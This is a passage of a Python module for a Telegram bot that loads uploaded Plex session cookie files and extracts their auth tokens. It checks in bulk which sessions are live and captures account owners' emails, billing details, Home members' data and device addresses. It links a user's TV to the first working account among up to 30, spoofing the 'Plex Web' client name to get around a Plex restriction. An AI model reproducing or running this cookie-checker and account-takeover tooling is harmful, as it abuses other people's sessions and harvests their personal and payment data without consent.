"""Plex session checker + TV (plex.tv/link) login for @NexaLoginn_bot.

Requests only, no browser, no cloudscraper. Plex's web session is
recognised from the ``plex_tv_auth`` cookie: it is a URL-encoded JSON
object with the full account snapshot (id, username, email, roles,
subscription, ``authentication_token``). The inner
``authentication_token`` (20-char opaque legacy token) is sent as the
``X-Plex-Token`` header on every plex.tv call. It is used in memory
only and NEVER printed, logged, or put in any capture dict.

Real endpoints (all verified live 2026-12-07, see below):
  - GET  https://plex.tv/api/v2/user
         200 with a valid token (full account object); 401 without
         one: {"errors":[{"code":1001,"message":"User could not be
         authenticated","status":401}]}.
  - GET  https://plex.tv/api/v2/user/subscriptions
         200 with a valid token (list; mode lifetime/monthly/yearly,
         renewsAt, canceled...); 401 without one.
  - GET  https://plex.tv/api/v2/devices
         200 with a valid token (players + servers, name/product/
         platform/provides/lastSeenAt); 401 without one.
  - GET  https://plex.tv/api/v2/resources
         200 with a valid token (media servers the account can
         reach, incl. owned flag); 401 without one.
  - GET  https://plex.tv/users/account (XML)
         422 "Invalid token" without auth — the JSON /api/v2/user
         endpoint is used instead.
  - POST https://plex.tv/api/v2/pins (no ``strong``)
         201 with {"id", "code"} where code is the 4-character code
         the TV shows at plex.tv/link. With {"strong": true} the
         code is a long opaque string instead (not the TV code).
         Requires the X-Plex-Client-Identifier header (400
         "X-Plex-Client-Identifier is missing" without it).
  - GET  https://plex.tv/api/v2/pins/{id}
         200 with the pin; gains an ``authToken`` once linked.
  - PUT  https://plex.tv/api/v2/pins/link {"code": "XXXX"}
         with a valid X-Plex-Token: 404 {"errors":[{"code":1020,
         "message":"Code not found or expired","status":404}]} for
         a dummy code — proving endpoint + payload shape (a bad
         token gives 401 instead). A real 4-char TV code links the
         device to the account (204, empty body; the pin then
         carries an ``authToken``). GOTCHA: the link endpoint
         only allows the action for a recognised client product —
         X-Plex-Product "Nexa Checker" gets 403 {"code":1068,
         "message":"This action is not available for this
         device."} even for a valid code, while "Plex Web" links
         fine (proven end to end 2026-12-07 with a self-created
         pin: 201 -> PUT /pins/link -> 204 -> GET pin shows
         authToken). The module therefore sends "Plex Web" for
         the link call. A 403/1068 means the product was rejected,
         NOT that the code is bad.

Capture (never invented; "—" for unexposed fields): username, email,
title/friendly name, user ID, country, locale, joined date, email
confirmed, 2FA, Plex Pass (yes/no), plan (Lifetime/Monthly/Yearly),
subscription status, renews-at, subscription ID, devices (name,
product, platform, last seen), servers (owned media servers).
Device/server tokens and the account authToken are NEVER included
in capture output.
"""

import json
import os
import re
import urllib.parse
from datetime import datetime, timezone

import requests

import proxyconf  # noqa: E402  (central proxy config + fallback)
import uiformat  # noqa: E402

PLEX_TIMEOUT = 20
MAX_ACCOUNTS_PER_CODE = 30

USER_URL = "https://plex.tv/api/v2/user"
SUBSCRIPTIONS_URL = "https://plex.tv/api/v2/user/subscriptions"
DEVICES_URL = "https://plex.tv/api/v2/devices"
RESOURCES_URL = "https://plex.tv/api/v2/resources"
PINS_URL = "https://plex.tv/api/v2/pins"
LINK_URL = "https://plex.tv/api/v2/pins/link"
HOME_USERS_URL = "https://plex.tv/api/v2/home/users"
SETTINGS_URL = "https://plex.tv/api/v2/user/settings"

USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
              "AppleWebKit/537.36 (KHTML, like Gecko) "
              "Chrome/128.0.0.0 Safari/537.36")

REQUIRED_COOKIES = ("plex_tv_auth",)
# Cookies that may carry the token directly (bare-token exports).
TOKEN_COOKIES = ("plex_tv_auth", "X-Plex-Token", "authToken",
                 "X-Plex-Auth-Token")

_CODE_RE = re.compile(r"(?<!\w)([A-Za-z0-9]{4})(?!\w)")
_TOKEN_RE = re.compile(r"[A-Za-z0-9\-_]{20}")
_PLEX_AUTH_RE = re.compile(
    r"plex_tv_auth=([^;\s]+)", re.IGNORECASE)


def extract_plex_code(text):
    """First 4-character Plex link code in ``text`` ("" if none).

    Plex TV link codes are exactly 4 alphanumeric characters,
    generated uppercase with digits (e.g. "6N84"). A plain
    lowercase 4-letter word such as "code" is NOT a code, so
    candidates must contain a digit or be all-uppercase.
    """
    if not text:
        return ""
    for match in _CODE_RE.finditer(str(text)):
        candidate = match.group(1)
        if (any(ch.isdigit() for ch in candidate)
                or candidate.isupper()):
            return candidate.upper()
    return ""


def plex_link_status():
    """Honest one-liner about what the bot can do for Plex TV."""
    return ("Plex TV login works from the bot: send a Plex cookie "
            "file (it must have the plex_tv_auth session cookie), "
            "then send the 4-character code from your TV — the bot "
            "links the TV to the first account that works. Send the "
            "code fast, it expires after about 10 minutes.")


# ---------------------------------------------------------------- parsing
def _regex_fallback(text):
    """Rescue cookies by regex from messy/scattered text.

    Finds ``plex_tv_auth=<value>`` (URL-encoded JSON or a bare
    token) and any bare ``name=value`` pairs. Never raises.
    """
    found = {}
    if not text:
        return found
    try:
        for match in _PLEX_AUTH_RE.finditer(text):
            value = match.group(1).strip().strip("\"'")
            if value and "plex_tv_auth" not in found:
                found["plex_tv_auth"] = value
        for match in re.finditer(
                r"(?<![\w\-])([A-Za-z0-9_\-\.]{2,40})=([^\s;\"',]+)",
                text):
            name, value = match.group(1), match.group(2)
            if name not in found and len(value) >= 2:
                found[name] = value
    except Exception:
        pass
    return found


def _json_cookies(obj):
    """Cookie dict from a Cookie-Editor / EditThisCookie export."""
    found = {}
    try:
        if isinstance(obj, dict):
            items = obj.get("cookies") or obj.get("items") or []
            if isinstance(items, dict):
                items = [{"name": k, "value": v}
                         for k, v in items.items()]
        elif isinstance(obj, list):
            items = obj
        else:
            return found
        for item in items:
            if not isinstance(item, dict):
                continue
            name = item.get("name")
            value = item.get("value")
            if name and value is not None:
                found[str(name)] = str(value)
    except Exception:
        pass
    return found


def _looks_netscape(parts):
    return (len(parts) >= 7
            and parts[0].startswith(".")
            and parts[1] in ("TRUE", "FALSE"))


def parse_plex_cookies_text(text):
    """Parse Plex cookies from messy/scattered text. Never raises.

    Handles Netscape tab-separated exports (skipping the header /
    comment lines, tolerating ``#HttpOnly_`` prefixes and
    space-separated lines), JSON exports, raw ``name=value`` header
    chunks, and free prose with a buried ``plex_tv_auth``. The
    first value seen for a name wins (duplicates are the same
    session re-exported).
    """
    found = {}
    if not text:
        return found
    text = str(text)
    # JSON export first (whole-document JSON).
    stripped = text.strip().lstrip("\ufeff")
    if stripped[:1] in ("[", "{"):
        try:
            found.update(_json_cookies(json.loads(stripped)))
        except Exception:
            pass
        if found.get("plex_tv_auth"):
            return found
    for raw in text.splitlines():
        line = raw.strip().lstrip("\ufeff")
        if not line:
            continue
        if line.startswith("#") and not line.startswith("#HttpOnly_"):
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        parts = line.split("\t")
        if len(parts) < 7:
            parts = line.split()
        if _looks_netscape(parts):
            name, value = parts[5], parts[6]
            if name and name not in found:
                found[name] = value
            continue
        if "=" in line and ";" in line:
            for chunk in line.split(";"):
                chunk = chunk.strip()
                if "=" not in chunk:
                    continue
                name, value = chunk.split("=", 1)
                name, value = name.strip(), value.strip().strip("\"'")
                if name and value and name not in found:
                    found[name] = value
            continue
        if "=" in line:
            name, value = line.split("=", 1)
            name, value = name.strip(), value.strip().strip("\"'")
            if name and value and name not in found:
                found[name] = value
    if not found.get("plex_tv_auth"):
        found.update({k: v for k, v in _regex_fallback(text).items()
                      if k not in found})
    return found


def parse_plex_cookies_bytes(data):
    """Parse Plex cookies from uploaded file bytes. Never raises."""
    if not data:
        return {}
    if isinstance(data, (bytes, bytearray)):
        for encoding in ("utf-8", "utf-8-sig", "latin-1"):
            try:
                return parse_plex_cookies_text(
                    bytes(data).decode(encoding))
            except Exception:
                continue
        return {}
    return parse_plex_cookies_text(data)


def _plex_auth_snapshot(cookies):
    """Decoded ``plex_tv_auth`` JSON snapshot, or None.

    The cookie value is a URL-encoded JSON object (id, username,
    email, roles, subscription, authentication_token). A value that
    is already plain JSON, or a bare 20-char token, is handled too.
    """
    raw = (cookies or {}).get("plex_tv_auth") or ""
    if not raw:
        return None
    for candidate in (raw, urllib.parse.unquote(raw)):
        try:
            obj = json.loads(candidate)
        except Exception:
            continue
        if isinstance(obj, dict) and obj.get("authentication_token"):
            return obj
    return None


def plex_token(cookies):
    """The account X-Plex-Token for these cookies ("" if none).

    Prefers the ``authentication_token`` inside the decoded
    ``plex_tv_auth`` snapshot; falls back to a bare token value in
    any known token cookie. The token is returned for the caller's
    immediate API calls only — never print or log it.
    """
    cookies = cookies or {}
    snapshot = _plex_auth_snapshot(cookies)
    if snapshot:
        token = snapshot.get("authentication_token") or ""
        if token:
            return str(token)
    for name in TOKEN_COOKIES:
        value = cookies.get(name) or ""
        if value and _TOKEN_RE.fullmatch(str(value).strip()):
            return str(value).strip()
    return ""


def plex_client_id(cookies):
    """Stable client identifier for X-Plex headers, if exported."""
    cookies = cookies or {}
    for name in ("plex_tv_client_id", "plex_tv_client_identifier"):
        value = (cookies.get(name) or "").strip()
        if value:
            return value
    return "plex-checker-bot"


def validate_cookies(cookies):
    """True when the cookies can carry a Plex session at all."""
    return bool(plex_token(cookies))


def plex_capture(cookies):
    """Instant capture from the ``plex_tv_auth`` snapshot alone.

    No network: username/email/plan come straight from the cookie.
    Used as the base capture before the live endpoints enrich it.
    """
    snapshot = _plex_auth_snapshot(cookies or {})
    if not snapshot:
        return {}
    sub = snapshot.get("subscription") or {}
    return {
        "user_id": snapshot.get("id"),
        "uuid": snapshot.get("uuid"),
        "username": snapshot.get("username"),
        "email": snapshot.get("email"),
        "title": snapshot.get("title"),
        "joined_at": snapshot.get("joined_at"),
        "roles": snapshot.get("roles") or [],
        "plex_pass": bool((snapshot.get("roles") or [])
                          and "plexpass" in
                          [str(r).lower()
                           for r in snapshot.get("roles") or []]),
        "plan": (sub.get("plan") or ""),
        "subscription_status": (sub.get("status") or ""),
        "subscription_active": sub.get("active"),
    }


# ---------------------------------------------------------------- requests
def _plex_headers(cookies, token=None, product=None):
    headers = {
        "accept": "application/json",
        "user-agent": USER_AGENT,
        "X-Plex-Client-Identifier": plex_client_id(cookies),
        "X-Plex-Product": product or "Nexa Checker",
        "X-Plex-Version": "4.0.0" if product else "1.0",
        "X-Plex-Platform": "Chrome",
        "X-Plex-Device": "Windows" if product else "Chrome",
    }
    token = token if token is not None else plex_token(cookies)
    if token:
        headers["X-Plex-Token"] = token
    return headers


def _default_request(cookies, method, url, payload=None, token=None,
                     product=None):
    """One plex.tv API call. Returns {"status", "json"|None,
    "text", "error"|None}. The token travels as a header only,
    never in a query string or a log line. ``product`` overrides
    X-Plex-Product (the /pins/link endpoint only allows the action
    for a recognised product such as "Plex Web")."""
    try:
        session = proxyconf.make_session()
        resp = session.request(
            method, url, headers=_plex_headers(cookies, token, product),
            json=payload if payload is not None else None,
            timeout=PLEX_TIMEOUT)
    except Exception as exc:  # noqa: BLE001 - never crash the loop
        return {"status": None, "json": None, "text": "",
                "error": type(exc).__name__}
    data = None
    ctype = resp.headers.get("Content-Type", "")
    if "json" in ctype:
        try:
            data = resp.json()
        except Exception:
            data = None
    return {"status": resp.status_code, "json": data,
            "text": resp.text or "", "error": None}


def _epoch_to_date(value):
    """Epoch seconds (or ms) -> YYYY-MM-DD, or "" when unusable."""
    try:
        num = int(value)
    except (TypeError, ValueError):
        return ""
    if num > 10_000_000_000:  # milliseconds
        num //= 1000
    try:
        return datetime.fromtimestamp(num, tz=timezone.utc).strftime(
            "%Y-%m-%d")
    except (OverflowError, OSError, ValueError):
        return ""


def _parse_user(body):
    """Account fields from GET /api/v2/user — EVERY field it
    carries. No tokens kept (authToken and the per-service tokens
    are dropped; only service identifiers are kept)."""
    body = body or {}
    sub = body.get("subscription") or {}
    roles = [str(r) for r in (body.get("roles") or [])]
    profile = body.get("profile") or {}
    services = []
    for service in (body.get("services") or []):
        if isinstance(service, dict) and service.get("identifier"):
            services.append(str(service["identifier"]))
    return {
        "user_id": body.get("id"),
        "uuid": body.get("uuid"),
        "username": body.get("username"),
        "email": body.get("email"),
        "title": body.get("title"),
        "friendly_name": body.get("friendlyName"),
        "country": body.get("country"),
        "locale": body.get("locale"),
        "confirmed": body.get("confirmed"),
        "joined_at": _epoch_to_date(body.get("joinedAt")),
        "two_factor": body.get("twoFactorEnabled"),
        "backup_codes": body.get("backupCodesCreated"),
        "has_password": body.get("hasPassword"),
        "email_only_auth": body.get("emailOnlyAuth"),
        "protected": body.get("protected"),
        "restricted": body.get("restricted"),
        "guest": body.get("guest"),
        "anonymous": body.get("anonymous"),
        "experimental_features": body.get("experimentalFeatures"),
        "ads_consent": body.get("adsConsent"),
        "ads_consent_set_at": _epoch_to_date(body.get("adsConsentSetAt")),
        "ads_consent_reminder_at": _epoch_to_date(
            body.get("adsConsentReminderAt")),
        "mailing_list_active": body.get("mailingListActive"),
        "mailing_list_status": body.get("mailingListStatus"),
        "attribution_partner": body.get("attributionPartner"),
        "scrobble_types": body.get("scrobbleTypes"),
        "roles": roles,
        "entitlements": body.get("entitlements") or [],
        "services": services,
        "plex_pass": ("plexpass" in [r.lower() for r in roles]
                      or bool(sub.get("active"))),
        "plan": (sub.get("plan") or ""),
        "subscription_status": (sub.get("status") or ""),
        "subscription_description": body.get("subscriptionDescription"),
        "payment_service": sub.get("paymentService"),
        "subscribed_at": sub.get("subscribedAt"),
        "subscription_features": sub.get("features") or [],
        "subscription_feature_count": len(sub.get("features") or []),
        "home": body.get("home"),
        "home_admin": body.get("homeAdmin"),
        "home_size": body.get("homeSize"),
        "max_home_size": body.get("maxHomeSize"),
        "remember_expires_at": _epoch_to_date(
            body.get("rememberExpiresAt")),
        "profile": {
            "auto_select_audio": profile.get("autoSelectAudio"),
            "default_audio_language": profile.get("defaultAudioLanguage"),
            "default_subtitle_language": profile.get(
                "defaultSubtitleLanguage"),
            "auto_select_subtitle": profile.get("autoSelectSubtitle"),
            "default_subtitle_forced": profile.get(
                "defaultSubtitleForced"),
            "watched_indicator": profile.get("watchedIndicator"),
            "media_reviews_visibility": profile.get(
                "mediaReviewsVisibility"),
            "media_posts_visibility": profile.get("mediaPostsVisibility"),
            "clear_logos_visibility": profile.get("clearLogosVisibility"),
        },
    }


def _parse_subscriptions(body):
    """Primary subscription from GET /api/v2/user/subscriptions —
    every field (price, currency, country, flags, dates)."""
    items = body if isinstance(body, list) else []
    if not items:
        return {}
    sub = items[0] if isinstance(items[0], dict) else {}
    mode = (sub.get("mode") or "").lower()
    plan = {"lifetime": "Lifetime", "monthly": "Monthly",
            "yearly": "Yearly"}.get(mode, mode.title() if mode else "")
    billing = sub.get("billing") or {}
    return {
        "subscription_id": sub.get("id"),
        "plan": plan,
        "plan_mode": mode,
        "subscription_status": ("Active" if not sub.get("canceled")
                                else "Canceled"),
        "subscription_state": sub.get("state"),
        "subscription_type": sub.get("type"),
        "renews_at": _epoch_to_date(sub.get("renewsAt")),
        "starts_at": _epoch_to_date(sub.get("startsAt")),
        "ends_at": _epoch_to_date(sub.get("endsAt")),
        "subscription_canceled": sub.get("canceled"),
        "subscription_country": sub.get("countryCode"),
        "subscription_currency": sub.get("currency"),
        "next_billing_price": sub.get("nextBillingPeriodPrice"),
        "tax_amount": sub.get("taxAmount"),
        "on_hold": sub.get("onHold"),
        "grace_period": sub.get("gracePeriod"),
        "can_cancel": sub.get("canCancel"),
        "can_reactivate": sub.get("canReactivate"),
        "can_upgrade": sub.get("canUpgrade"),
        "can_upsell": sub.get("canUpsell"),
        "can_downgrade": sub.get("canDowngrade"),
        "can_convert": sub.get("canConvert"),
        "can_retry_charge": sub.get("canRetryCharge"),
        "transfer": sub.get("transfer"),
        "payment_method_id": billing.get("paymentMethodId"),
    }


def _parse_devices(body):
    """Device/player list from GET /api/v2/devices — every field
    per device (token dropped). No cap: the full list is kept."""
    devices = []
    for item in (body if isinstance(body, list) else []):
        if not isinstance(item, dict):
            continue
        connections = item.get("connections") or []
        devices.append({
            "device_id": item.get("id"),
            "name": item.get("name"),
            "product": item.get("product"),
            "platform": item.get("platform"),
            "platform_version": item.get("platformVersion"),
            "device": item.get("device"),
            "model": item.get("model"),
            "vendor": item.get("vendor"),
            "provides": item.get("provides"),
            "public_address": item.get("publicAddress"),
            "client_identifier": item.get("clientIdentifier"),
            "presence": item.get("presence"),
            "screen_resolution": item.get("screenResolution"),
            "screen_density": item.get("screenDensity"),
            "connection_count": len(connections),
            "sync_lists": item.get("syncLists"),
            "created_at": item.get("createdAt"),
            "last_seen": item.get("lastSeenAt"),
        })
    return devices


def _parse_resources(body):
    """Media servers from GET /api/v2/resources (tokens dropped)."""
    servers = []
    for item in (body if isinstance(body, list) else []):
        if not isinstance(item, dict):
            continue
        connections = item.get("connections") or []
        servers.append({
            "server_id": item.get("id"),
            "name": item.get("name"),
            "product": item.get("product"),
            "product_version": item.get("productVersion"),
            "platform": item.get("platform"),
            "platform_version": item.get("platformVersion"),
            "device": item.get("device"),
            "provides": item.get("provides"),
            "owned": item.get("owned"),
            "owner_id": item.get("ownerId"),
            "home": item.get("home"),
            "presence": item.get("presence"),
            "public_address": item.get("publicAddress"),
            "public_address_matches": item.get("publicAddressMatches"),
            "https_required": item.get("httpsRequired"),
            "relay": item.get("relay"),
            "synced": item.get("synced"),
            "search_enabled": item.get("searchEnabled"),
            "client_identifier": item.get("clientIdentifier"),
            "connection_count": len(connections),
            "created_at": item.get("createdAt"),
            "last_seen": item.get("lastSeenAt"),
        })
    return servers


def _parse_home_users(body):
    """Plex Home: the home itself + its managed users.

    Returns {"home": {...}, "home_users": [...]}. Managed users
    carry id/uuid/title/username/email, admin/guest/restricted/
    protected flags, restriction profile and updated date.
    """
    body = body or {}
    home = {
        "home_id": body.get("id"),
        "home_name": body.get("name"),
        "guest_enabled": body.get("guestEnabled"),
        "guest_user_id": body.get("guestUserID"),
        "home_subscription": body.get("subscription"),
    }
    users = []
    for item in (body.get("users") or []):
        if not isinstance(item, dict):
            continue
        sub = item.get("subscription") or {}
        users.append({
            "user_id": item.get("id"),
            "uuid": item.get("uuid"),
            "title": item.get("title"),
            "username": item.get("username"),
            "email": item.get("email"),
            "friendly_name": item.get("friendlyName"),
            "admin": item.get("admin"),
            "guest": item.get("guest"),
            "restricted": item.get("restricted"),
            "restriction_profile": item.get("restrictionProfile"),
            "protected": item.get("protected"),
            "has_password": item.get("hasPassword"),
            "updated_at": _epoch_to_date(item.get("updatedAt")),
            "subscription_active": sub.get("active") if sub else None,
            "subscription_plan": (sub.get("plan") if sub else None),
        })
    return {"home": home, "home_users": users}


def _parse_settings(body):
    """User settings from GET /api/v2/user/settings.

    A list of {id, type} plus the parsed JSON value where it is
    small; the big "experience" UI blob is kept as its key set
    only (it is interface state, not account facts).
    """
    settings = []
    for item in (body if isinstance(body, list) else []):
        if not isinstance(item, dict):
            continue
        value = item.get("value")
        parsed = None
        if isinstance(value, str) and len(value) < 500:
            try:
                parsed = json.loads(value)
            except Exception:
                parsed = None
        settings.append({
            "id": item.get("id"),
            "type": item.get("type"),
            "value": parsed if parsed is not None else None,
            "value_len": len(str(value)) if value is not None else 0,
        })
    return settings


def fetch_plex_capture(cookies, request_fn=None):
    """Full capture: user + subscriptions + devices + resources.

    Returns {"account", "detail"} where account merges the cookie
    snapshot with the live endpoints. Any single endpoint failing
    does not kill the others; a 401 anywhere means the session is
    dead. The token is never in the returned account.
    """
    req = request_fn or _default_request
    account = plex_capture(cookies)
    token = plex_token(cookies)
    if not token:
        return account, "no Plex session token in the cookie file"
    detail = ""
    for url, parser, key in (
            (USER_URL, _parse_user, None),
            (SUBSCRIPTIONS_URL, _parse_subscriptions, None),
            (DEVICES_URL, _parse_devices, "devices"),
            (RESOURCES_URL, _parse_resources, "servers"),
            (HOME_USERS_URL, _parse_home_users, None),
            (SETTINGS_URL, _parse_settings, "settings")):
        try:
            resp = req(cookies, "GET", url, None)
        except Exception as exc:  # noqa: BLE001
            detail = "request failed: %s" % type(exc).__name__
            continue
        if resp.get("error"):
            detail = "request failed: %s" % resp["error"]
            continue
        status = resp.get("status")
        if status == 401:
            return account, "session rejected (HTTP 401)"
        if status == 403 and "URL Blocked" in (resp.get("text") or ""):
            return account, "endpoint blocked here (HTTP 403 URL Blocked)"
        if status == 404:
            # Optional endpoint this account/server does not expose
            # (e.g. no home) — not a session failure.
            detail = "endpoint not available (HTTP 404)"
            continue
        if status != 200:
            detail = "endpoint returned HTTP %s" % status
            continue
        parsed = parser(resp.get("json"))
        if key:
            account[key] = parsed
        elif isinstance(parsed, dict):
            for field, value in parsed.items():
                if value not in (None, "", []):
                    account[field] = value
                elif field not in account:
                    account[field] = value
    devices = account.get("devices") or []
    servers = account.get("servers") or []
    home_users = account.get("home_users") or []
    account["device_count"] = len(devices)
    account["server_count"] = len(servers)
    account["home_user_count"] = len(home_users)
    if account.get("username") or account.get("email"):
        account["status"] = "alive"
    return account, detail


def check_plex_session(cookies, request_fn=None):
    """Check one Plex session. Returns {"ok", "verdict", "detail",
    "account"} with verdict in {"ok", "cookie_expired", "blocked",
    "failed"}. A 401 means the token is dead/expired; a 403 "URL
    Blocked" page means the endpoint is blocked from here (an infra
    block, not proof the cookie is dead)."""
    if not validate_cookies(cookies):
        return {"ok": False, "verdict": "cookie_expired", "detail":
                "no Plex session token in the cookie file",
                "account": {}}
    account, detail = fetch_plex_capture(cookies, request_fn)
    if detail.startswith("session rejected"):
        return {"ok": False, "verdict": "cookie_expired",
                "detail": detail, "account": account}
    if detail.startswith("endpoint blocked"):
        return {"ok": False, "verdict": "blocked", "detail": detail,
                "account": account}
    if account.get("status") == "alive":
        return {"ok": True, "verdict": "ok",
                "detail": "session alive", "account": account}
    return {"ok": False, "verdict": "failed",
            "detail": detail or "session check failed",
            "account": account}


def check_one_account(cookies, request_fn=None):
    """Check one account (same shape as the other service modules)."""
    return check_plex_session(cookies, request_fn)


def check_accounts(accounts, progress_cb=None, check_fn=None):
    """Check many accounts. ``accounts`` is a list of {"cookies":
    {...}, "capture": {...}}. ``progress_cb`` is called as
    ``progress_cb(done, total, label)`` before each check. Returns
    {"results", "tried", "total"}. A check is read-only."""
    accounts = list(accounts or [])
    total = len(accounts)
    check = check_fn or check_one_account
    results = []
    for idx, acc in enumerate(accounts, start=1):
        capture = acc.get("capture") or {}
        label = (capture.get("email") or capture.get("username")
                 or "account %d" % idx)
        if progress_cb is not None:
            try:
                progress_cb(idx, total, label)
            except Exception:
                pass
        res = check(acc.get("cookies") or {})
        merged = dict(capture or {})
        merged.update(res.get("account") or {})
        res = dict(res)
        res["account"] = merged
        results.append(res)
    return {"results": results, "tried": len(results), "total": total}


# ---------------------------------------------------------------- TV login
def create_link_pin(request_fn=None):
    """Create a fresh 4-character link PIN (what a TV shows).

    POST /api/v2/pins WITHOUT ``strong`` returns 201 with {"id",
    "code"} where code is the 4-character code for plex.tv/link.
    Returns {"ok", "id", "code", "detail"}. The bot does not need
    this for TV login (the TV creates its own PIN), but it proves
    the PIN endpoint and documents the flow.
    """
    req = request_fn or _default_request
    try:
        resp = req({}, "POST", PINS_URL, None)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "id": None, "code": "",
                "detail": "request failed: %s" % type(exc).__name__}
    if resp.get("error"):
        return {"ok": False, "id": None, "code": "",
                "detail": "request failed: %s" % resp["error"]}
    if resp.get("status") == 201:
        body = resp.get("json") or {}
        code = str(body.get("code") or "")
        if len(code) == 4 and body.get("id"):
            return {"ok": True, "id": body.get("id"), "code": code,
                    "detail": "pin created"}
    return {"ok": False, "id": None, "code": "",
            "detail": "pin endpoint returned HTTP %s"
                      % resp.get("status")}


def _classify_link(resp):
    """(verdict, detail) for a PUT /pins/link response.

    200/204 -> success (device linked; 204 has an empty body);
    404 code 1020 -> invalid_code (code not found or expired);
    401 -> bad_cookie (the account token was rejected); 403 code
    1068 -> failed (Plex rejected the client product — the code
    was never evaluated); anything else -> failed.
    """
    status = resp.get("status")
    body = resp.get("json") or {}
    errors = body.get("errors") or []
    code = errors[0].get("code") if errors else None
    message = errors[0].get("message") if errors else ""
    if status in (200, 204):
        return "success", "TV linked to this account"
    if status == 404 and code == 1020:
        return "invalid_code", "code not found or expired"
    if status == 404:
        return "invalid_code", "code not found or expired"
    if status == 401:
        return "bad_cookie", "account token rejected (HTTP 401)"
    if status == 403 and code == 1068:
        return "failed", ("link not available for this device "
                          "(HTTP 403 code 1068 — Plex rejected the "
                          "client product; the code was not "
                          "evaluated)")
    if status == 400:
        return "failed", "link rejected (HTTP 400%s)" % (
            (": %s" % message) if message else "")
    if status == 403 and "URL Blocked" in (resp.get("text") or ""):
        return "failed", "link endpoint blocked here (HTTP 403)"
    return "failed", "link endpoint returned HTTP %s%s" % (
        status, (": %s" % message) if message else "")


def link_plex_tv(cookies, code, request_fn=None):
    """Link a TV to this account with its 4-character code.

    PUT /api/v2/pins/link {"code": code} with the account's
    X-Plex-Token. Returns {"ok", "verdict", "detail", "account"}
    where verdict is "success" | "invalid_code" | "bad_cookie" |
    "failed". The code is used in memory only, never logged.
    """
    code = (code or "").strip().upper()
    if len(code) != 4 or not code.isalnum():
        return {"ok": False, "verdict": "invalid_code",
                "detail": "not a 4-character Plex link code",
                "account": {}}
    if not validate_cookies(cookies):
        return {"ok": False, "verdict": "bad_cookie",
                "detail": "no Plex session token in the cookie file",
                "account": {}}
    req = request_fn or _default_request
    try:
        if request_fn is None:
            # The link endpoint only allows the action for a
            # recognised client product (e.g. "Plex Web"); a
            # custom product gets 403 code 1068 even for a valid
            # code. See the module docstring.
            resp = req(cookies, "PUT", LINK_URL, {"code": code},
                       product="Plex Web")
        else:
            resp = req(cookies, "PUT", LINK_URL, {"code": code})
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "request failed: %s" % type(exc).__name__,
                "account": {}}
    if resp.get("error"):
        return {"ok": False, "verdict": "failed",
                "detail": "request failed: %s" % resp["error"],
                "account": {}}
    verdict, detail = _classify_link(resp)
    if verdict != "success":
        return {"ok": False, "verdict": verdict, "detail": detail,
                "account": {}}
    account, _detail = fetch_plex_capture(cookies, request_fn)
    return {"ok": True, "verdict": "success", "detail": detail,
            "account": account}


def try_one_plex_account(cookies, code, request_fn=None):
    """Check one account, then try the TV code on it.

    Returns {"ok", "verdict", "detail", "account"} where verdict is
    "success" | "invalid_code" | "bad_cookie" | "failed". A dead
    session is "bad_cookie" (never reported as a bad code).
    """
    session = check_plex_session(cookies, request_fn)
    if not session.get("ok"):
        verdict = ("bad_cookie"
                   if session.get("verdict") in
                   ("cookie_expired", "blocked", "failed")
                   else "failed")
        return {"ok": False, "verdict": verdict,
                "detail": session.get("detail") or "",
                "account": session.get("account") or {}}
    result = link_plex_tv(cookies, code, request_fn)
    if result.get("ok"):
        merged = dict(session.get("account") or {})
        merged.update(result.get("account") or {})
        result = dict(result)
        result["account"] = merged
    else:
        result = dict(result)
        result["account"] = session.get("account") or {}
    return result


def try_plex_login(code, accounts, progress_cb=None, attempt_fn=None,
                   max_accounts=MAX_ACCOUNTS_PER_CODE):
    """Try a 4-character TV code on loaded accounts, one by one.

    Returns {"ok", "verdict", "account", "tried", "total",
    "last_detail"} where verdict is "success" | "invalid_code" |
    "bad_cookie" | "failed" | "no_accounts". Stops at the first
    account that links the TV.
    """
    accounts = list(accounts or [])[:max_accounts]
    total = len(accounts)
    if total == 0:
        return {"ok": False, "verdict": "no_accounts", "account": None,
                "tried": 0, "total": 0,
                "last_detail": "no valid accounts loaded"}
    attempt = attempt_fn or try_one_plex_account
    tried = 0
    last_detail = ""
    saw_invalid = 0
    saw_bad_cookie = 0
    for acc in accounts:
        tried += 1
        capture = acc.get("capture") or {}
        label = (capture.get("email") or capture.get("username")
                 or "account %d" % tried)
        if progress_cb is not None:
            try:
                progress_cb(tried, total, label)
            except Exception:
                pass
        res = attempt(acc.get("cookies") or {}, code)
        last_detail = res.get("detail") or ""
        if res.get("ok"):
            merged = dict(capture or {})
            merged.update(res.get("account") or {})
            return {"ok": True, "verdict": "success",
                    "account": merged,
                    "tried": tried, "total": total,
                    "last_detail": last_detail}
        if res.get("verdict") == "invalid_code":
            saw_invalid += 1
        elif res.get("verdict") == "bad_cookie":
            saw_bad_cookie += 1
    if saw_invalid == tried:
        verdict = "invalid_code"
    elif saw_bad_cookie == tried:
        verdict = "bad_cookie"
    else:
        verdict = "failed"
    return {"ok": False, "verdict": verdict, "account": None,
            "tried": tried, "total": total,
            "last_detail": last_detail}


# ---------------------------------------------------------------- format
def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    return str(value).encode("utf-8", errors="replace").decode("utf-8")


def format_plex_progress(tried, total, label=""):
    """One-line progress text for a Plex TV-code attempt."""
    bar = uiformat.progress_bar(tried, total)
    text = ("📺 <b>Plex TV login:</b> %s %d/%d" % (bar, tried, total))
    if label:
        text += "\nTrying %s…" % uiformat.safe(label)
    return text


def format_plex_success(account):
    """Success reply: FULL capture for one live Plex account (HTML).

    Same spirit as the other services' HIT blocks, but with
    everything Plex exposes: account, Plex Pass (incl. payment
    provider, subscribed date, renewal price), Home members, the
    FULL device list (no cap) and the full server list. "—" for
    anything not exposed. The raw cookie / auth token / device
    tokens / service tokens are NEVER printed here. Country comes
    from /api/v2/user (not the request IP).
    """
    account = account or {}
    plex_pass = account.get("plex_pass")
    plan = account.get("plan") or ""
    plan_label = {"lifetime": "Lifetime", "monthly": "Monthly",
                  "yearly": "Yearly"}.get(str(plan).lower(), plan)
    price = account.get("next_billing_price")
    currency = account.get("subscription_currency")
    price_label = ("—" if price is None else
                   "%s %s" % (currency or "", price))
    rows = [
        ("Username", _fmt(account.get("username"))),
        ("Email", _fmt(account.get("email"))),
        ("Name", _fmt(account.get("friendly_name")
                      or account.get("title"))),
        ("User ID", _fmt(account.get("user_id"))),
